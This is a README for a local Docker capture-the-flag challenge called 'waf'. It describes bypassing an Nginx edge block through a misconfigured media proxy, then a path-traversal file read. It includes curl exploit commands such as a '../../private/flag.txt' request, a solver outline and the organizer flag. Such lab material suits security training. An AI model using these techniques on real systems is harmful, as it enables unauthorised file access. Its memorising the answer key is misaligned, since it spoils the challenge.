# waf

A self-contained WAF origin-exposure and arbitrary-file-read challenge for Intigriti.

## Story

Arden Systems hosts **waf**, an enterprise document workspace. The public service is placed behind an Nginx edge policy that blocks a retired document renderer.

Branding assets are delivered through a separate media service. That service was intended to proxy only `/static/`, but its reverse-proxy configuration forwards every path to the private application origin. The public page loads its company mark from the media service, so the unprotected origin URL appears naturally in the browser Network panel.

The retired renderer contains a path traversal. It is blocked on the public edge but remains exploitable through the media URL.

Everything runs locally through Docker Compose. No DNS record, Cloudflare account or Intigriti infrastructure modification is required.

## Architecture

```text
http://target:80                         http://target:8081
      │                                         │
  waf-edge                                  waf-media
  Nginx WAF                           unrestricted proxy mistake
      │                                         │
      └──────────────────┬──────────────────────┘
                         │ private Docker network
                         ▼
                    waf-origin:9000
                    Python application
```

- `waf-edge` publishes port `80` and blocks the complete legacy-renderer route.
- `waf-media` publishes port `8081` and mistakenly proxies the complete application.
- Both proxies join a public `frontend` bridge for their published ports and the isolated `backend` network for origin traffic.
- `waf-origin` joins only the isolated `backend` network and publishes no host port.
- Every process runs as an unprivileged `challenge` user.

## Build and run

```bash
docker compose -p waf up --build -d
```

Open:

```text
http://127.0.0.1
```

Check the containers:

```bash
docker compose -p waf ps
```

Stop the challenge:

```bash
docker compose -p waf down
```

There is no `/health` route. The origin readiness check uses a local TCP connection and creates no player session.

## One-shot solve

From the project root:

```bash
cd solve
./solve.sh http://127.0.0.1
```

If the current directory is already `waf/solve`:

```bash
./solve.sh http://127.0.0.1
```

The solver:

1. loads the public workspace;
2. reads the media port used by the branding asset;
3. confirms that the public edge returns HTTP 403;
4. requests the same legitimate file through the media URL;
5. exploits the path traversal directly through that URL;
6. prints the flag.

Only Bash, curl and Python 3 are required on the solving machine.

## Intended manual solution

### 1. Identify the protected feature

Open **Compatibility** and use **Open legacy preview**. The request is visible in the Network panel:

```text
GET /api/documents/legacy-preview?file=launch-readiness.txt
```

The public edge blocks it:

```bash
curl -i \
  'http://127.0.0.1/api/documents/legacy-preview?file=launch-readiness.txt'
```

Expected response:

```text
HTTP/1.1 403 Forbidden
X-WAF-Policy: legacy-renderer-block
```

### 2. Observe the media origin

The company mark is actually loaded from:

```text
http://127.0.0.1:8081/static/arden-mark.svg
```

This request appears during normal page loading. The corresponding port is also present in the initial HTML configuration:

```html
<meta name="waf-media-port" content="8081">
```

### 3. Test the same API through the media URL

```bash
curl \
  'http://127.0.0.1:8081/api/documents/legacy-preview?file=launch-readiness.txt'
```

It succeeds because the media Nginx configuration proxies every path to the private origin without the edge WAF rule.

### 4. Exploit the renderer

```bash
curl --path-as-is \
  'http://127.0.0.1:8081/api/documents/legacy-preview?file=../../private/flag.txt'
```

The response contains the flag.

## Intended-path boundaries

- The public block is enforced by the dedicated `waf-edge` Nginx container.
- The Python origin contains no WAF simulation.
- The origin container publishes no host port.
- The media URL is disclosed by a real branding request during normal page loading.
- The edge blocks the complete vulnerable route, avoiding traversal-encoding bypasses there.
- Alternate path spellings do not reach the vulnerable handler.
- The media reverse-proxy mistake is the only exposed route to the unfiltered origin.
- The flag exists only at `/app/private/flag.txt` in `waf-origin`.
- Normal document APIs use a fixed ID-to-filename mapping.
- Static-file serving verifies that resolved paths remain below `/app/static`.
- Absolute filesystem paths are rejected by the legacy renderer.
- Unsupported HTTP methods cannot reach the file-reading operation.
- Player state is isolated with a `session` cookie.
- All containers drop Linux capabilities and enable `no-new-privileges`.

## Project structure

```text
waf/
├── compose.yml
├── Dockerfile
├── flag.txt
├── README.md
├── edge/
│   └── nginx.conf
├── media/
│   └── nginx.conf
├── solve/
│   └── solve.sh
└── src/
    ├── server.py
    ├── data/
    │   └── documents/
    │       ├── incident-handbook.txt
    │       ├── launch-readiness.txt
    │       ├── q4-capacity.csv
    │       ├── retention-policy.md
    │       └── vendor-onboarding.md
    └── static/
        ├── app.js
        ├── arden-mark.svg
        ├── index.html
        └── style.css
```

## Organizer notes

- Project, Compose project and image prefix: `waf`.
- Public edge port: `80`.
- Misconfigured media port: `8081`.
- Private origin port: `9000`; it is never published.
- Runtime: Python 3.12 standard library and Nginx.
- Restarting the origin resets all in-memory sessions.
- Replace `flag.txt` before production deployment if another event flag is required.

Organizer flag:

```text
INTIGRITI{01f0425c-3b04-48da-80e7-f9763e598abd}
```
